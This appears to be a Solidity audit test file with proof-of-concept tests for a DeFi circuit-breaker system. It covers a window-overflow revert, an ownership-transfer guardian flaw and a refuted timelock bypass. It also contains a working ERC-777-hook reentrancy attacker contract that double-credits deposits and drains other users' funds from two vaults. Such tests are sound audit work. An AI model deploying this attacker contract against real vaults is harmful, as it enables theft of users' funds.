// SPDX-License-Identifier: MIT
pragma solidity ^0.8.29;

import { IPayable } from "@reactive/src/interfaces/IPayable.sol";
import { IReactive } from "@reactive/src/interfaces/IReactive.sol";
import { DetectionWatch } from "../../src/breaker/DetectionWatch.sol";
import { BreakerReceiver } from "../../src/breaker/BreakerReceiver.sol";
import { IBreakerReceiver } from "../../src/breaker/IBreakerReceiver.sol";
import { FreezableVault } from "../../src/breaker/FreezableVault.sol";
import { GuardianController } from "../../src/breaker/GuardianController.sol";
import { SettlementVault } from "../../src/clearing/SettlementVault.sol";
import { IERC20Minimal } from "../../src/interfaces/IERC20Minimal.sol";
import { OmniTest } from "../utils/OmniHarness.sol";

/// @notice ERC-777-style token: calls the sender's `tokensToSend` hook BEFORE moving balances, as ERC-777 does.
contract HookToken {
    mapping(address => uint256) public balanceOf;
    mapping(address => mapping(address => uint256)) public allowance;

    function mint(address to, uint256 a) external {
        balanceOf[to] += a;
    }

    function approve(address s, uint256 a) external returns (bool) {
        allowance[msg.sender][s] = a;
        return true;
    }

    function transfer(address to, uint256 a) external returns (bool) {
        balanceOf[msg.sender] -= a;
        balanceOf[to] += a;
        return true;
    }

    function transferFrom(address from, address to, uint256 a) external returns (bool) {
        if (from.code.length != 0) HookReceiver(from).tokensToSend(a);
        allowance[from][msg.sender] -= a;
        balanceOf[from] -= a;
        balanceOf[to] += a;
        return true;
    }
}

interface HookReceiver {
    function tokensToSend(uint256 a) external;
}

interface IDepositVault {
    function deposit(uint256 amount) external;
    function withdraw(uint256 amount) external;
    function balanceOf(address) external view returns (uint256);
}

/// @notice Re-enters `deposit` once from the ERC-777 send hook.
contract ReentrantDepositor is HookReceiver {
    IDepositVault internal vault;
    HookToken internal token;
    bool internal entered;

    constructor(IDepositVault v, HookToken t) {
        vault = v;
        token = t;
        t.approve(address(v), type(uint256).max);
    }

    function attack(uint256 a) external {
        vault.deposit(a);
    }

    function tokensToSend(uint256 a) external {
        if (entered) return;
        entered = true;
        vault.deposit(a);
    }

    function cashOut() external {
        vault.withdraw(vault.balanceOf(address(this)));
    }
}

contract BreakerAuditPoC is OmniTest {
    uint256 internal constant WITHDRAWAL_TOPIC = uint256(keccak256("Withdrawal(address,uint256)"));
    address internal constant EMITTER_ADDR = address(0x4E71C);

    /// @notice C-07: DetectionWatch computes `windowStart + r.windowSeconds` in checked uint64. A large window (for
    ///         example type(uint64).max meaning "never reset") passes the constructor, and from the second event on
    ///         react() reverts with an arithmetic panic. Every metric event is then billed and nothing can trip.
    function test_C07_largeWindowMakesReactRevert() public {
        DetectionWatch w = new DetectionWatch{ value: 1 ether }(
            SEPOLIA,
            EMITTER_ADDR,
            WITHDRAWAL_TOPIC,
            keccak256("scope"),
            DetectionWatch.Rule(0, 1000, type(uint64).max),
            400_000
        );
        DetectionWatch.Destination[] memory d = new DetectionWatch.Destination[](1);
        d[0] = DetectionWatch.Destination(BASE_SEPOLIA, IBreakerReceiver(address(0xBEEF)));
        w.setDestinations(d);

        IReactive.LogRecord memory r;
        r.chainId = SEPOLIA;
        r.contractAddress = EMITTER_ADDR;
        r.topic0 = WITHDRAWAL_TOPIC;
        r.data = abi.encode(uint256(10));
        r.opCode = 2;

        deliver(address(w), r); // first event: windowStart == 0 short-circuits
        vm.warp(block.timestamp + 1);
        r.data = abi.encode(uint256(5000)); // would breach the cumulative cap
        vm.prank(SYSTEM_ADDR);
        (bool ok,) = address(w).call(abi.encodeCall(IReactive.react, (r)));
        assertFalse(ok, "react() reverted (uint64 overflow), no trip");
        assertEq(w.tripped(), 0);
    }

    /// @notice C-08: balance-delta deposit without a reentrancy guard. With a token that has a pre-transfer hook
    ///         (ERC-777 tokensToSend), re-entering deposit makes the outer delta include the inner deposit, so the
    ///         attacker is credited 3x for 2x deposited and can withdraw other users' funds. Shown on SettlementVault.
    function test_C08_settlementVaultDepositDoubleCreditWithHookToken() public {
        HookToken t = new HookToken();
        SettlementVault v =
            new SettlementVault(IPayable(payable(address(proxy))), address(0xE9), IERC20Minimal(address(t)));
        address honest = makeAddr("honest");
        t.mint(honest, 1000);
        vm.startPrank(honest);
        t.approve(address(v), 1000);
        v.deposit(1000);
        vm.stopPrank();

        ReentrantDepositor atk = new ReentrantDepositor(IDepositVault(address(v)), t);
        t.mint(address(atk), 1000);
        atk.attack(500);
        assertEq(v.balanceOf(address(atk)), 1500, "credited 1500 for 1000 deposited");
        atk.cashOut();
        assertEq(t.balanceOf(address(atk)), 1500, "500 of the honest user's funds taken");
        assertEq(t.balanceOf(address(v)), 500, "vault now insolvent vs honest balance 1000");
    }

    /// @notice C-08 on FreezableVault (same pattern).
    function test_C08_freezableVaultDepositDoubleCreditWithHookToken() public {
        HookToken t = new HookToken();
        FreezableVault v = new FreezableVault(IBreakerReceiver(address(0)), bytes32(0), address(t));
        address honest = makeAddr("honest");
        t.mint(honest, 1000);
        vm.startPrank(honest);
        t.approve(address(v), 1000);
        v.deposit(1000);
        vm.stopPrank();

        ReentrantDepositor atk = new ReentrantDepositor(IDepositVault(address(v)), t);
        t.mint(address(atk), 1000);
        atk.attack(500);
        assertEq(v.balanceOf(address(atk)), 1500);
    }

    /// @notice C-10: transferOwnership does not revoke the constructor-granted guardian role. A former owner (or a
    ///         compromised former owner key) can still trip.
    function test_C10_previousOwnerStaysGuardianAfterTransfer() public {
        address oldOwner = makeAddr("old");
        address newOwner = makeAddr("new");
        GuardianController g = new GuardianController(oldOwner);
        vm.prank(oldOwner);
        g.transferOwnership(newOwner);
        assertTrue(g.isGuardian(oldOwner));
        vm.prank(oldOwner);
        g.trip(bytes32(0), "still works");
        assertEq(g.tripCount(bytes32(0)), 1);
    }

    /// @notice Refutes timelock bypass: a fresh trip during a pending unfreeze cancels it, and an executeUnfreeze
    ///         attempted afterwards reverts. Also: a non-proxy caller cannot trip even with the right rvmId.
    function test_refuted_unfreezeTimelockCannotBeBypassed() public {
        address watch = address(0xB4);
        address guardian = makeAddr("guardian");
        BreakerReceiver rcv = new BreakerReceiver(IPayable(payable(address(proxy))), watch, guardian, 1 hours);
        bytes32 scope = keccak256("s");
        bytes memory payload = abi.encodeCall(IBreakerReceiver.trip, (address(0), scope, SEPOLIA, address(1), 1));
        (, bool ok,) = proxy.execute(address(rcv), payload, 200_000, watch);
        assertTrue(ok);

        vm.prank(guardian);
        rcv.requestUnfreeze(scope);
        vm.warp(block.timestamp + 30 minutes);
        (, ok,) = proxy.execute(address(rcv), payload, 200_000, watch); // fresh trip
        assertTrue(ok);
        vm.warp(block.timestamp + 2 hours);
        vm.prank(guardian);
        vm.expectRevert(abi.encodeWithSelector(BreakerReceiver.NoUnfreezePending.selector, scope));
        rcv.executeUnfreeze(scope);
        assertTrue(rcv.isFrozen(scope));

        vm.prank(makeAddr("anyone"));
        vm.expectRevert();
        rcv.trip(watch, keccak256("other"), SEPOLIA, address(1), 1);
    }
}
